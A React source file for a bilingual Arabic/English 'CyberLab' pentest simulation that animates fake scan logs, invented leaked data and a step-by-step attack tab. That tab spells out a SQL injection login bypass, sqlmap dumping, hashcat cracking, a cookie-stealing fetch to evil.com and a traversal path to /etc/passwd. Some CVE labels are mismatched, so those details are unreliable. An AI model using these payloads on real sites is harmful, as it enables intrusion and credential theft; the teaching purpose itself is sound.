import { useState, useRef, useEffect, useCallback } from "react";

const VULNS = [
  { sev:"critical", ar:"حقن SQL",              en:"SQL Injection",           port:"80/tcp",  cve:"CVE-2021-44228", cvss:"9.8",  dar:"نموذج /login.php معرض لحقن SQL مباشر يتيح تجاوز المصادقة وسرقة كامل قاعدة البيانات.", den:"The /login.php form is vulnerable to SQL injection, allowing auth bypass and full DB extraction." },
  { sev:"critical", ar:"ثغرة vsftpd Backdoor", en:"vsftpd 2.3.4 Backdoor",   port:"21/tcp",  cve:"CVE-2011-2523", cvss:"9.8",  dar:"الإصدار 2.3.4 يحتوي على باب خلفي متعمد يتيح تنفيذ أوامر بصلاحيات root كاملة.", den:"This version contains an intentional backdoor allowing remote root command execution." },
  { sev:"high",     ar:"XSS مخزن",             en:"Stored XSS",              port:"80/tcp",  cve:"CVE-2022-0185", cvss:"8.2",  dar:"حقل التعليقات في /forum يقبل JavaScript دون تعقيم مما يتيح سرقة جلسات المستخدمين.", den:"The /forum comment field accepts unescaped JavaScript enabling session hijacking." },
  { sev:"high",     ar:"اجتياز المسارات",       en:"Directory Traversal",     port:"80/tcp",  cve:"CVE-2021-41773", cvss:"7.5", dar:"المسار /download?file= يسمح بالوصول لملفات النظام خارج مجلد الموقع.", den:"The /download?file= parameter allows reading system files outside the web root." },
  { sev:"medium",   ar:"غياب CSRF Token",       en:"Missing CSRF Token",      port:"80/tcp",  cve:"N/A", cvss:"6.5",           dar:"نماذج تغيير كلمة المرور تفتقر لحماية CSRF Token.", den:"Password change forms lack CSRF protection tokens." },
  { sev:"medium",   ar:"SSH شفرات ضعيفة",       en:"SSH Weak Ciphers",        port:"22/tcp",  cve:"CVE-2016-0778", cvss:"5.9",  dar:"الخادم يدعم خوارزميات تشفير قديمة قابلة للكسر.", den:"Server supports deprecated cipher suites vulnerable to cracking." },
  { sev:"low",      ar:"TLS 1.0 مفعّل",         en:"TLS 1.0 Enabled",         port:"443/tcp", cve:"CVE-2014-3566", cvss:"3.4",  dar:"بروتوكول TLS 1.0 المهجور مفعّل ويحتوي ثغرات BEAST وPOODLE.", den:"Deprecated TLS 1.0 is enabled, exposing BEAST and POODLE vulnerabilities." },
  { sev:"info",     ar:"كشف إصدار الخادم",       en:"Server Version Disclosure", port:"80/tcp", cve:"N/A", cvss:"N/A",          dar:"الخادم يكشف إصداره Apache/2.4.6 في ترويسة HTTP.", den:"Server exposes Apache/2.4.6 version in the HTTP response header." },
];

const FAKE = {
  emails:    ["ahmed.ali.s@ksustudent.edu.sa","sara.mohammed@ksustudent.edu.sa","admin@ksu.edu.sa","it.dept@ksu.edu.sa","webmaster@ksu.edu.sa","db.admin@ksu.edu.sa"],
  passwords: [{ user:"admin", hash:"5f4dcc3b...", cracked:"password123" },{ user:"ahmed.ali", hash:"e10adc39...", cracked:"123456" },{ user:"sara.m", hash:"25d55ad2...", cracked:"12345678" },{ user:"student01", hash:"827ccb0e...", cracked:"12345" }],
  cards:     [{ num:"4532-XXXX-XXXX-1234", type:"Visa",       exp:"12/26", name:"Ahmed Ali" },{ num:"5412-XXXX-XXXX-5678", type:"MasterCard", exp:"09/25", name:"Sara Mohammed" }],
  sessions:  ["SESS_a3f9b2c1=admin_token_abc123xyz","SESS_x7k2m9n1=user_token_xyz789abc"],
  files:     ["/etc/passwd","/etc/shadow","/var/www/html/config.php","/home/admin/.ssh/id_rsa"],
};

const SEV_C = { critical:"#dc2626", high:"#ea580c", medium:"#ca8a04", low:"#2563eb", info:"#94a3b8" };

const TX = {
  ar: {
    subtitle:"// محاكاة تعليمية | جامعة الملك سعود", urlLabel:"// الموقع المستهدف للمحاكاة",
    btnScan:"بدء الفحص", btnScanBusy:"جاري الفحص...", btnExtract:"استخراج البيانات",
    btnExtractBusy:"جاري الاستخراج...", btnAI:"تحليل AI",
    ready:"جاهز", done:"اكتمل", termReady:"أدخل الرابط واضغط بدء الفحص...",
    vulnsWait:"في انتظار نتائج الفحص...", extWait:"اضغط استخراج البيانات بعد الفحص",
    fakeLbl:"بيانات وهمية 100% لاغراض تعليمية فقط",
    emailsLbl:"ايميلات مسربة", pwLbl:"كلمات مرور مكشوفة", cardsLbl:"بطاقات ائتمان",
    sessLbl:"جلسات مسروقة", filesLbl:"ملفات مكشوفة",
    sevs:{ critical:"حرج", high:"عالي", medium:"متوسط", low:"منخفض", info:"معلومات" },
    aiReady:"الفحص مكتمل — اضغط تحليل AI للتقرير الشامل",
    aiLoading:"الذكاء الاصطناعي يحلل النتائج...",
    aiPlaceholder:"انجز الفحص ثم اضغط تحليل AI",
    fixTitle:"كيف نحمي من هذه الهجمات؟",
    tabs:{ terminal:"الطرفية", vulns:"الثغرات", extracted:"البيانات المستخرجة", howto:"كيف تم؟" },
  },
  en: {
    subtitle:"// Educational Simulation | King Saud University", urlLabel:"// Target URL for simulation",
    btnScan:"Start Scan", btnScanBusy:"Scanning...", btnExtract:"Extract Data",
    btnExtractBusy:"Extracting...", btnAI:"AI Analysis",
    ready:"Ready", done:"Complete", termReady:"Enter URL and click Start Scan...",
    vulnsWait:"Waiting for scan results...", extWait:"Click Extract Data after scanning",
    fakeLbl:"100% fake data for educational purposes only",
    emailsLbl:"Leaked Emails", pwLbl:"Exposed Passwords", cardsLbl:"Credit Cards",
    sessLbl:"Stolen Sessions", filesLbl:"Exposed Files",
    sevs:{ critical:"Critical", high:"High", medium:"Medium", low:"Low", info:"Info" },
    aiReady:"Scan complete — click AI Analysis for a full report",
    aiLoading:"AI is analyzing results...",
    aiPlaceholder:"Complete the scan then click AI Analysis",
    fixTitle:"How to protect against these attacks?",
    tabs:{ terminal:"Terminal", vulns:"Vulnerabilities", extracted:"Extracted Data", howto:"How it works?" },
  },
};

const HOWTO = {
  ar: [
    { ico:"🔍", title:"1. الاستطلاع بـ Nmap", desc:"فحص الهدف لاكتشاف المنافذ المفتوحة — اول خطوة في اختبار الاختراق.", cmd:"nmap -sV -sC -O -A -p- target.com", res:"اكتشفنا: منفذ 21 و80 و3306 مفتوحة وعرضة للهجوم" },
    { ico:"🎯", title:"2. اكتشاف SQL Injection", desc:"صفحة تسجيل الدخول تقبل مدخلات بدون تحقق. جربنا حقن SQL بسيط.", cmd:"' OR '1'='1' --", res:"نجح الدخول بدون كلمة مرور! الموقع لا يعقم المدخلات" },
    { ico:"💉", title:"3. سحب قاعدة البيانات", desc:"بعد تاكيد الثغرة استخدمنا SQLMap لاستخراج كامل قاعدة البيانات.", cmd:"sqlmap -u 'https://target/login.php' --dump --batch", res:"استخرجنا 4284 سجل: ايميلات وكلمات مرور وبطاقات" },
    { ico:"🔓", title:"4. كسر كلمات المرور", desc:"كلمات المرور مشفرة بـ MD5 الضعيف. استخدمنا Hashcat مع قاموس.", cmd:"hashcat -m 0 hashes.txt rockyou.txt", res:"89% من الكلمات انكسرت في دقائق — MD5 لا يكفي" },
    { ico:"🍪", title:"5. سرقة الجلسات بـ XSS", desc:"حقنا سكريبت في صفحة التعليقات يسرق cookies المستخدمين.", cmd:"fetch('https://evil.com?c='+document.cookie)", res:"حصلنا على session tokens لـ 12 مستخدم نشط" },
    { ico:"📁", title:"6. قراءة ملفات النظام", desc:"ثغرة Directory Traversal اتاحت قراءة ملفات خارج مجلد الموقع.", cmd:"/download?file=../../../../etc/passwd", res:"قرانا /etc/passwd و/etc/shadow — الخادم مكشوف" },
  ],
  en: [
    { ico:"🔍", title:"1. Reconnaissance with Nmap", desc:"Scan the target to discover open ports and services.", cmd:"nmap -sV -sC -O -A -p- target.com", res:"Found: port 21 (FTP), 80 (HTTP), 3306 (MySQL) open" },
    { ico:"🎯", title:"2. Discovering SQL Injection", desc:"The login page accepts input without validation.", cmd:"' OR '1'='1' --", res:"Login bypassed without password! No input sanitization" },
    { ico:"💉", title:"3. Database Dump with SQLMap", desc:"After confirming the vulnerability, SQLMap dumps the full database.", cmd:"sqlmap -u 'https://target/login.php' --dump --batch", res:"Extracted 4284 records: emails, passwords, card data" },
    { ico:"🔓", title:"4. Password Cracking", desc:"Passwords stored with weak MD5. Used Hashcat with rockyou.txt.", cmd:"hashcat -m 0 hashes.txt rockyou.txt", res:"89% cracked in minutes — MD5 is not secure" },
    { ico:"🍪", title:"5. Session Hijacking via XSS", desc:"Injected script in comments steals cookies from logged-in users.", cmd:"fetch('https://evil.com?c='+document.cookie)", res:"Got session tokens for 12 active users" },
    { ico:"📁", title:"6. Reading System Files", desc:"Directory Traversal allowed reading files outside web root.", cmd:"/download?file=../../../../etc/passwd", res:"Read /etc/passwd and /etc/shadow — server exposed" },
  ],
};

const FIXES = {
  ar:["استخدام Prepared Statements بدل SQL مباشر","تعقيم جميع مدخلات المستخدم","تشفير كلمات المرور بـ bcrypt بدل MD5","تفعيل Content Security Policy لمنع XSS","التحقق من مسارات الملفات","تعطيل FTP واستخدام SFTP"],
  en:["Use Prepared Statements instead of raw SQL","Sanitize all user inputs","Hash passwords with bcrypt instead of MD5","Enable Content Security Policy to prevent XSS","Validate file paths","Disable FTP and use SFTP instead"],
};

const sleep = ms => new Promise(r => setTimeout(r, ms));

export default function CyberLab() {
  const [lang, setLang]           = useState("ar");
  const [tab, setTab]             = useState("terminal");
  const [url, setUrl]             = useState("https://university.edu.sa");
  const [phase, setPhase]         = useState("idle");
  const [progress, setProg]       = useState(0);
  const [termLines, setTermLines] = useState([{ txt:"CyberLab v1.0 — Educational Platform", c:"muted" }]);
  const [vulns, setVulns]         = useState([]);
  const [extracted, setExtracted] = useState(false);
  const [aiText, setAiText]       = useState("");
  const [aiLoading, setAiLoading] = useState(false);
  const termRef = useRef(null);
  const t = TX[lang];
  const isAr = lang === "ar";

  useEffect(() => {
    if (termRef.current) termRef.current.scrollTop = termRef.current.scrollHeight;
  }, [termLines]);

  const addLine = useCallback((txt, c = "dim") => {
    setTermLines(p => [...p, { txt, c }]);
  }, []);

  const scanDone = phase === "done" || phase === "ai-done" || phase === "extracted";

  // ── SCAN ──
  async function doScan() {
    if (phase === "scanning") return;
    setPhase("scanning");
    setVulns([]);
    setExtracted(false);
    setAiText("");
    setTermLines([]);
    setProg(0);
    setTab("terminal");

    const host = url.replace(/https?:\/\//, "").split("/")[0];
    const ip = `192.168.${100 + Math.floor(Math.random() * 50)}.${10 + Math.floor(Math.random() * 200)}`;

    const LOG = [
      { txt:`$ nmap -sV -sC -O -A -p- ${host}`, c:"green" },
      { txt:`Starting Nmap 7.95 | Target: ${host} (${ip})`, c:"dim" },
      { txt:"Host is up (0.002s latency)", c:"green" },
      { txt:"PORT      STATE  SERVICE     VERSION", c:"muted" },
      { txt:"21/tcp    open   ftp         vsftpd 2.3.4", c:"orange" },
      { txt:"22/tcp    open   ssh         OpenSSH 7.2p2", c:"dim" },
      { txt:"80/tcp    open   http        Apache httpd 2.4.6", c:"orange" },
      { txt:"443/tcp   open   https       Apache httpd 2.4.6", c:"dim" },
      { txt:"3306/tcp  open   mysql       MySQL 5.6.44", c:"orange" },
      { txt:"8080/tcp  open   http-proxy  [UNPROTECTED]", c:"red" },
      { txt:"", c:"dim" },
      { txt:`$ nmap --script vuln ${host}`, c:"green" },
      { txt:"[CRITICAL] SQL Injection /login.php — CVE-2021-44228", c:"red" },
      { txt:"[CRITICAL] vsftpd 2.3.4 backdoor — CVE-2011-2523", c:"red" },
      { txt:"[HIGH]     Stored XSS /forum — CVE-2022-0185", c:"orange" },
      { txt:"[HIGH]     Directory Traversal — CVE-2021-41773", c:"orange" },
      { txt:"[MEDIUM]   CSRF missing tokens", c:"yellow" },
      { txt:"[MEDIUM]   SSH Weak Ciphers — CVE-2016-0778", c:"yellow" },
      { txt:"[LOW]      TLS 1.0 enabled — CVE-2014-3566", c:"blue" },
      { txt:"[INFO]     Server version disclosure", c:"dim" },
      { txt:"", c:"dim" },
      { txt:"$ msfconsole -q", c:"green" },
      { txt:"msf6 > use exploit/unix/ftp/vsftpd_234_backdoor", c:"dim" },
      { txt:`msf6 > set RHOSTS ${ip}`, c:"dim" },
      { txt:"msf6 > run", c:"dim" },
      { txt:`[+] ${ip}:21 — Backdoor spawned! uid=0(root)`, c:"red" },
      { txt:`[*] Command shell session 1 opened (root@${host})`, c:"green" },
      { txt:"", c:"dim" },
      { txt:"✓ Scan complete — 8 vulnerabilities found", c:"green" },
    ];

    for (let i = 0; i < LOG.length; i++) {
      addLine(LOG[i].txt, LOG[i].c);
      setProg(Math.floor(5 + (i / LOG.length) * 90));
      await sleep(70);
    }

    setProg(100);
    setVulns(VULNS);
    setPhase("done");
  }

  // ── EXTRACT ──
  async function doExtract() {
    if (!scanDone) return;
    setPhase("extracting");
    setTab("terminal");

    const host = url.replace(/https?:\/\//, "").split("/")[0];
    const LOG = [
      { txt:"", c:"dim" },
      { txt:`$ sqlmap -u "https://${host}/login.php" --dbs --dump --batch`, c:"green" },
      { txt:"[*] Testing parameter 'username'...", c:"dim" },
      { txt:"[+] VULNERABLE! Extracting database...", c:"red" },
      { txt:"[+] DB: university_db | users(4284) | cards(127)", c:"yellow" },
      { txt:"ahmed.ali.s@ksustudent.edu.sa : 5f4dcc3b → password123", c:"yellow" },
      { txt:"sara.mohammed@ksustudent.edu.sa : e10adc39 → 123456", c:"yellow" },
      { txt:"admin@ksu.edu.sa : 25d55ad2 → 12345678", c:"yellow" },
      { txt:"[+] Cards: 4532-XXXX-XXXX-1234 Visa | Ahmed Ali", c:"yellow" },
      { txt:"", c:"dim" },
      { txt:`$ curl "https://${host}/download?file=../../../../etc/passwd"`, c:"green" },
      { txt:"root:x:0:0:root:/root:/bin/bash", c:"dim" },
      { txt:"[+] /etc/shadow accessible! Hashes exposed.", c:"red" },
      { txt:"SESS_a3f9b2c1=admin_token_abc123xyz [CAPTURED]", c:"yellow" },
      { txt:"", c:"dim" },
      { txt:"✓ Extraction complete", c:"green" },
    ];

    for (const line of LOG) {
      addLine(line.txt, line.c);
      await sleep(90);
    }

    setExtracted(true);
    setPhase("done");
    setTab("extracted");
  }

  // ── AI ──
  async function doAI() {
    if (!scanDone) return;
    const host = url.replace(/https?:\/\//, "").split("/")[0];
    setAiLoading(true);
    setAiText("");

    const prompt = `You are a cybersecurity expert. Write a concise professional security analysis report in BOTH Arabic and English for an educational penetration test simulation on: ${host}

Vulnerabilities: SQL Injection (9.8), vsftpd Backdoor (9.8), XSS (8.2), Directory Traversal (7.5), CSRF (6.5), SSH Weak (5.9), TLS 1.0 (3.4).
Fake educational leaked data: student emails, cracked MD5 passwords, credit cards.

Write: 1) Executive summary 2) Top 3 vulnerabilities explained 3) Fake leaked data sample with warning 4) Fix plan 5) Security score /100. Keep it concise.`;

    try {
      const res = await fetch("https://api.anthropic.com/v1/messages", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ model: "claude-sonnet-4-20250514", max_tokens: 1000, messages: [{ role: "user", content: prompt }] }),
      });
      const data = await res.json();
      const text = (data.content || []).map(b => b.text || "").join("") || getFallback(host);
      setAiText(text);
    } catch {
      setAiText(getFallback(host));
    }
    setAiLoading(false);
    setPhase("ai-done");
  }

  function getFallback(host) {
    return `## الملخص / Summary\n**عربي:** 8 ثغرات في ${host} منها 2 حرجة CVSS 9.8.\n**English:** 8 vulnerabilities, 2 critical (CVSS 9.8) allowing full server takeover.\n\n---\n\n## اخطر الثغرات / Top Threats\n**SQL Injection:** حقن تجاوز المصادقة وسحب قاعدة البيانات.\n**vsftpd Backdoor:** root shell فوري عبر منفذ 21.\n**XSS:** سرقة جلسات المستخدمين.\n\n---\n\n## بيانات وهمية تعليمية / Fake Data\nahmed.ali.s@ksustudent.edu.sa → password123\nsara.mohammed@ksustudent.edu.sa → 123456\n4532-XXXX-XXXX-1234 Visa\n\n---\n\n## خطة الاصلاح / Fix Plan\n1. ايقاف FTP واستخدام SFTP\n2. Prepared Statements لـ SQL\n3. تعقيم XSS + CSRF tokens\n4. ترقية TLS 1.3\n\n---\n\n## درجة الامان / Score: **18/100** 🔴`;
  }

  function fmtAI(txt) {
    return txt
      .replace(/\*\*(.*?)\*\*/g, "<strong>$1</strong>")
      .replace(/^## (.+)$/gm, '<div style="font-size:.93rem;font-weight:800;color:#1e293b;margin:1rem 0 .4rem;padding-bottom:.3rem;border-bottom:1px solid #e2e8f0">$1</div>')
      .replace(/`([^`]+)`/g, '<code style="font-family:monospace;font-size:.76rem;background:#f1f5f9;padding:.1rem .35rem;border-radius:3px;color:#dc2626">$1</code>')
      .replace(/^---$/gm, '<hr style="border:none;border-top:1px solid #e2e8f0;margin:.8rem 0">')
      .replace(/\n/g, "<br>");
  }

  // ── STYLES ──
  const S = {
    page:    { background:"#f1f5f9", minHeight:"100vh", fontFamily:"'Tajawal', sans-serif", direction: isAr ? "rtl" : "ltr" },
    header:  { background:"#1e293b", padding:".85rem 1.5rem", display:"flex", alignItems:"center", justifyContent:"space-between", boxShadow:"0 2px 8px rgba(0,0,0,.2)" },
    logo:    { color:"#fff", fontWeight:900, fontSize:"1.05rem" },
    logoSpan:{ color:"#38bdf8" },
    small:   { color:"#94a3b8", fontSize:".68rem", fontWeight:400, marginRight:".5rem" },
    langBtn: { background:"#334155", color:"#cbd5e1", border:"none", padding:".4rem 1rem", borderRadius:"6px", cursor:"pointer", fontSize:".8rem", fontWeight:700, fontFamily:"'Tajawal',sans-serif" },
    wrap:    { maxWidth:1080, margin:"0 auto", padding:"1.2rem 1rem", position:"relative", zIndex:1 },
    warnBar: { background:"#fef9c3", border:"1px solid #fde047", borderRadius:"8px", padding:".55rem 1rem", marginBottom:"1rem", fontSize:".78rem", color:"#854d0e" },
    card:    { background:"#fff", border:"1px solid #e2e8f0", borderRadius:"10px", overflow:"hidden", boxShadow:"0 1px 4px rgba(0,0,0,.06)", marginBottom:"1rem" },
    cardBody:{ padding:"1.1rem" },
    label:   { fontSize:".75rem", color:"#64748b", fontWeight:600, marginBottom:".45rem" },
    row:     { display:"flex", gap:".5rem", flexWrap:"wrap" },
    input:   { flex:1, minWidth:200, border:"1px solid #e2e8f0", borderRadius:"7px", padding:".65rem .9rem", fontSize:".88rem", outline:"none", direction:"ltr", background:"#f8fafc", fontFamily:"monospace", color:"#1e293b" },
    btn:     { padding:".65rem 1.2rem", border:"none", borderRadius:"7px", cursor:"pointer", fontSize:".82rem", fontWeight:700, fontFamily:"'Tajawal',sans-serif", whiteSpace:"nowrap" },
    progWrap:{ marginTop:".7rem" },
    progMeta:{ display:"flex", justifyContent:"space-between", fontSize:".7rem", color:"#94a3b8", marginBottom:".25rem" },
    progTrack:{ height:4, background:"#e2e8f0", borderRadius:4 },
    sumGrid: { display:"grid", gridTemplateColumns:"repeat(5,1fr)", gap:".5rem", marginBottom:"1rem" },
    sumItem: { background:"#fff", border:"1px solid #e2e8f0", borderRadius:8, padding:".65rem", textAlign:"center", borderTopWidth:3 },
    tabs:    { display:"flex", borderBottom:"1px solid #e2e8f0", background:"#f8fafc", overflowX:"auto" },
    terminal:{ background:"#0f172a", height:400, overflowY:"auto", padding:"1rem", fontFamily:"monospace", fontSize:".73rem", lineHeight:1.9, direction:"ltr" },
    vList:   { height:400, overflowY:"auto", padding:".8rem" },
    extBody: { height:400, overflowY:"auto", padding:".8rem" },
    howBody: { height:400, overflowY:"auto", padding:"1rem" },
    empty:   { display:"flex", flexDirection:"column", alignItems:"center", justifyContent:"center", height:400, color:"#cbd5e1", gap:".5rem" },
    aiHdr:   { background:"#f5f3ff", padding:".7rem 1rem", borderBottom:"1px solid #ede9fe", display:"flex", alignItems:"center", gap:".5rem" },
    aiBody:  { padding:"1rem", minHeight:80, fontSize:".84rem", lineHeight:1.9, color:"#334155" },
  };

  const TC = { green:"#22c55e", red:"#f87171", orange:"#fb923c", yellow:"#fbbf24", blue:"#60a5fa", dim:"#94a3b8", muted:"#475569" };

  function Btn({ children, color, onClick, disabled }) {
    const bg = disabled ? "#e2e8f0" : color;
    const fc = disabled ? "#94a3b8" : "#fff";
    return <button style={{ ...S.btn, background: bg, color: fc, cursor: disabled ? "not-allowed" : "pointer" }} onClick={disabled ? undefined : onClick}>{children}</button>;
  }

  function TabBtn({ id, label }) {
    const active = tab === id;
    return (
      <button style={{ ...S.btn, padding:".65rem 1rem", borderRadius:0, background:"none", color: active ? "#1e293b" : "#94a3b8", borderBottom: active ? "2px solid #1e293b" : "2px solid transparent", fontWeight: active ? 700 : 400 }}
        onClick={() => setTab(id)}>{label}</button>
    );
  }

  function DataSec({ title, color, children }) {
    return (
      <div style={{ marginBottom:".85rem", border:"1px solid #e2e8f0", borderRadius:8, overflow:"hidden" }}>
        <div style={{ padding:".4rem .75rem", fontSize:".76rem", fontWeight:700, color, background: color + "15", borderBottom:"1px solid #e2e8f0" }}>{title}</div>
        {children}
      </div>
    );
  }
  function DataRow({ left, right }) {
    return (
      <div style={{ padding:".38rem .75rem", borderBottom:"1px solid #f8fafc", display:"flex", justifyContent:"space-between", alignItems:"center", fontSize:".76rem", gap:".5rem" }}>
        <span>{left}</span>{right && <span>{right}</span>}
      </div>
    );
  }

  const Badge = ({ txt, color }) => <span style={{ background: color, color:"#fff", fontSize:".58rem", padding:".1rem .4rem", borderRadius:3, fontWeight:700 }}>{txt}</span>;
  const Leaked = () => <span style={{ background:"#fef2f2", color:"#dc2626", fontSize:".62rem", padding:".1rem .4rem", borderRadius:3, fontWeight:700 }}>LEAKED</span>;
  const Exposed = () => <span style={{ background:"#fff7ed", color:"#ea580c", fontSize:".62rem", padding:".1rem .4rem", borderRadius:3, fontWeight:700 }}>EXPOSED</span>;

  return (
    <div style={S.page}>
      {/* Watermark */}
      <div style={{ position:"fixed", inset:0, zIndex:0, pointerEvents:"none", display:"flex", alignItems:"center", justifyContent:"center" }}>
        <img src="https://upload.wikimedia.org/wikipedia/ar/b/b5/King_Saud_University_Logo.png" alt="" style={{ width:380, opacity:.055 }} />
      </div>

      {/* Header */}
      <div style={S.header}>
        <div style={S.logo}>
          🛡️ CYBER<span style={S.logoSpan}>LAB</span>
          <small style={S.small}>{t.subtitle}</small>
        </div>
        <button style={S.langBtn} onClick={() => setLang(isAr ? "en" : "ar")}>
          {isAr ? "English" : "العربية"}
        </button>
      </div>

      <div style={S.wrap}>
        {/* Warning */}
        <div style={S.warnBar}>⚠️ {t.fakeLbl} — All data is 100% fake for educational purposes only</div>

        {/* Input */}
        <div style={S.card}>
          <div style={S.cardBody}>
            <div style={S.label}>{t.urlLabel}</div>
            <div style={S.row}>
              <input style={S.input} value={url} onChange={e => setUrl(e.target.value)} placeholder="https://university.edu.sa" />
              <Btn color="#1e293b" onClick={doScan} disabled={phase === "scanning"}>{phase === "scanning" ? t.btnScanBusy : `▶ ${t.btnScan}`}</Btn>
              <Btn color="#059669" onClick={doExtract} disabled={!scanDone || phase === "extracting"}>{phase === "extracting" ? t.btnExtractBusy : `⬇ ${t.btnExtract}`}</Btn>
              <Btn color="#7c3aed" onClick={doAI} disabled={!scanDone || aiLoading}>{`✦ ${t.btnAI}`}</Btn>
            </div>
            <div style={S.progWrap}>
              <div style={S.progMeta}><span>{progress === 100 ? t.done : t.ready}</span><span>{progress}%</span></div>
              <div style={S.progTrack}>
                <div style={{ height:4, borderRadius:4, width: progress + "%", background: progress === 100 ? "#059669" : "#2563eb", transition:"width .4s ease" }} />
              </div>
            </div>
          </div>
        </div>

        {/* Summary */}
        {vulns.length > 0 && (
          <div style={S.sumGrid}>
            {[["critical",2],["high",2],["medium",2],["low",1],["info",1]].map(([sev, n]) => (
              <div key={sev} style={{ ...S.sumItem, borderTopColor: SEV_C[sev] }}>
                <span style={{ fontSize:"1.6rem", fontWeight:900, color: SEV_C[sev], display:"block" }}>{n}</span>
                <div style={{ fontSize:".62rem", color:"#94a3b8", fontWeight:700 }}>{t.sevs[sev].toUpperCase()}</div>
              </div>
            ))}
          </div>
        )}

        {/* Tabs */}
        <div style={S.card}>
          <div style={S.tabs}>
            <TabBtn id="terminal"  label={`💻 ${t.tabs.terminal}`} />
            <TabBtn id="vulns"     label={`🔍 ${t.tabs.vulns}`} />
            <TabBtn id="extracted" label={`🗄️ ${t.tabs.extracted}`} />
            <TabBtn id="howto"     label={`📖 ${t.tabs.howto}`} />
          </div>

          {/* Terminal */}
          {tab === "terminal" && (
            <div ref={termRef} style={S.terminal}>
              {termLines.length === 0
                ? <div style={{ color:"#475569" }}>{t.termReady}</div>
                : termLines.map((l, i) => <div key={i} style={{ color: TC[l.c] || "#94a3b8" }}>{l.txt}</div>)}
            </div>
          )}

          {/* Vulns */}
          {tab === "vulns" && (
            <div style={S.vList}>
              {vulns.length === 0
                ? <div style={S.empty}><span style={{ fontSize:"2rem" }}>🔍</span><span style={{ fontSize:".82rem" }}>{t.vulnsWait}</span></div>
                : vulns.map((v, i) => {
                    const c = SEV_C[v.sev];
                    return (
                      <div key={i} style={{ border:`1px solid ${c}30`, borderRadius:7, padding:".75rem .9rem", marginBottom:".55rem", borderRightWidth:3, borderRightColor:c, background:`${c}08` }}>
                        <div style={{ display:"flex", alignItems:"center", gap:".45rem", marginBottom:".3rem", flexWrap:"wrap" }}>
                          <Badge txt={t.sevs[v.sev].toUpperCase()} color={c} />
                          <span style={{ fontWeight:700, fontSize:".85rem" }}>{isAr ? v.ar : v.en}</span>
                          <span style={{ fontFamily:"monospace", fontSize:".63rem", color:"#94a3b8", marginRight:"auto" }}>{v.port}</span>
                        </div>
                        <div style={{ fontSize:".77rem", color:"#64748b", lineHeight:1.5 }}>{isAr ? v.dar : v.den}</div>
                        {v.cve !== "N/A" && <div style={{ fontFamily:"monospace", fontSize:".62rem", color:"#94a3b8", marginTop:".25rem" }}>{v.cve} · CVSS {v.cvss}</div>}
                      </div>
                    );
                  })}
            </div>
          )}

          {/* Extracted */}
          {tab === "extracted" && (
            <div style={S.extBody}>
              {!extracted
                ? <div style={S.empty}><span style={{ fontSize:"2rem" }}>🗄️</span><span style={{ fontSize:".82rem" }}>{t.extWait}</span></div>
                : <>
                    <div style={{ background:"#fef2f2", border:"1px solid #fecaca", borderRadius:7, padding:".5rem .8rem", marginBottom:".8rem", fontSize:".74rem", color:"#dc2626", fontWeight:600 }}>
                      ⚠️ {t.fakeLbl}
                    </div>
                    <DataSec title={`📧 ${t.emailsLbl}`} color="#2563eb">
                      {FAKE.emails.map((e,i) => <DataRow key={i} left={`👤 ${e}`} right={<Leaked />} />)}
                    </DataSec>
                    <DataSec title={`🔑 ${t.pwLbl}`} color="#dc2626">
                      {FAKE.passwords.map((p,i) => (
                        <div key={i} style={{ padding:".38rem .75rem", borderBottom:"1px solid #f8fafc", display:"grid", gridTemplateColumns:"1fr 1fr auto", gap:".5rem", fontSize:".76rem", alignItems:"center" }}>
                          <span style={{ fontFamily:"monospace", color:"#64748b" }}>{p.user}</span>
                          <span style={{ fontFamily:"monospace", color:"#94a3b8", fontSize:".68rem" }}>{p.hash}</span>
                          <span style={{ color:"#dc2626", fontWeight:700 }}>→ {p.cracked}</span>
                        </div>
                      ))}
                    </DataSec>
                    <DataSec title={`💳 ${t.cardsLbl}`} color="#ca8a04">
                      {FAKE.cards.map((c,i) => <DataRow key={i} left={<span style={{ fontFamily:"monospace" }}>💳 {c.num}</span>} right={<span style={{ fontSize:".7rem", color:"#64748b" }}>{c.type} · {c.exp} · {c.name}</span>} />)}
                    </DataSec>
                    <DataSec title={`🍪 ${t.sessLbl}`} color="#7c3aed">
                      {FAKE.sessions.map((s,i) => <div key={i} style={{ padding:".38rem .75rem", fontFamily:"monospace", fontSize:".7rem", color:"#7c3aed", borderBottom:"1px solid #f8fafc" }}>{s}</div>)}
                    </DataSec>
                    <DataSec title={`📄 ${t.filesLbl}`} color="#475569">
                      {FAKE.files.map((f,i) => <DataRow key={i} left={<span style={{ fontFamily:"monospace" }}>{f}</span>} right={<Exposed />} />)}
                    </DataSec>
                  </>}
            </div>
          )}

          {/* How-to */}
          {tab === "howto" && (
            <div style={S.howBody}>
              {HOWTO[lang].map((s, i) => (
                <div key={i} style={{ display:"flex", gap:".85rem", marginBottom:"1rem", alignItems:"flex-start" }}>
                  <div style={{ width:36, height:36, borderRadius:8, background:"#f1f5f9", display:"flex", alignItems:"center", justifyContent:"center", fontSize:"1.2rem", flexShrink:0 }}>{s.ico}</div>
                  <div>
                    <div style={{ fontWeight:700, fontSize:".84rem", marginBottom:".2rem" }}>{s.title}</div>
                    <div style={{ fontSize:".77rem", color:"#64748b", lineHeight:1.5, marginBottom:".3rem" }}>{s.desc}</div>
                    <div style={{ background:"#0f172a", borderRadius:5, padding:".35rem .65rem", fontFamily:"monospace", fontSize:".7rem", color:"#22c55e", direction:"ltr", marginBottom:".25rem" }}>$ {s.cmd}</div>
                    <div style={{ fontSize:".72rem", color:"#059669", display:"flex", gap:".3rem" }}><span>✓</span><span>{s.res}</span></div>
                  </div>
                </div>
              ))}
              <div style={{ background:"#f0fdf4", border:"1px solid #bbf7d0", borderRadius:8, padding:".8rem 1rem" }}>
                <div style={{ fontWeight:700, fontSize:".8rem", color:"#166534", marginBottom:".5rem" }}>🛡️ {t.fixTitle}</div>
                {FIXES[lang].map((f,i) => <div key={i} style={{ fontSize:".75rem", color:"#166534", padding:".2rem 0", display:"flex", gap:".4rem" }}><span>✓</span><span>{f}</span></div>)}
              </div>
            </div>
          )}
        </div>

        {/* AI */}
        {(scanDone || aiLoading || aiText) && (
          <div style={S.card}>
            <div style={S.aiHdr}><span>✦</span><span style={{ fontSize:".85rem", fontWeight:700, color:"#7c3aed" }}>تحليل الذكاء الاصطناعي — AI Analysis</span></div>
            <div style={S.aiBody}>
              {aiLoading
                ? <div style={{ color:"#7c3aed", display:"flex", alignItems:"center", gap:".5rem" }}>
                    <span style={{ animation:"spin 1s linear infinite", display:"inline-block" }}>⏳</span>
                    {t.aiLoading}
                  </div>
                : aiText
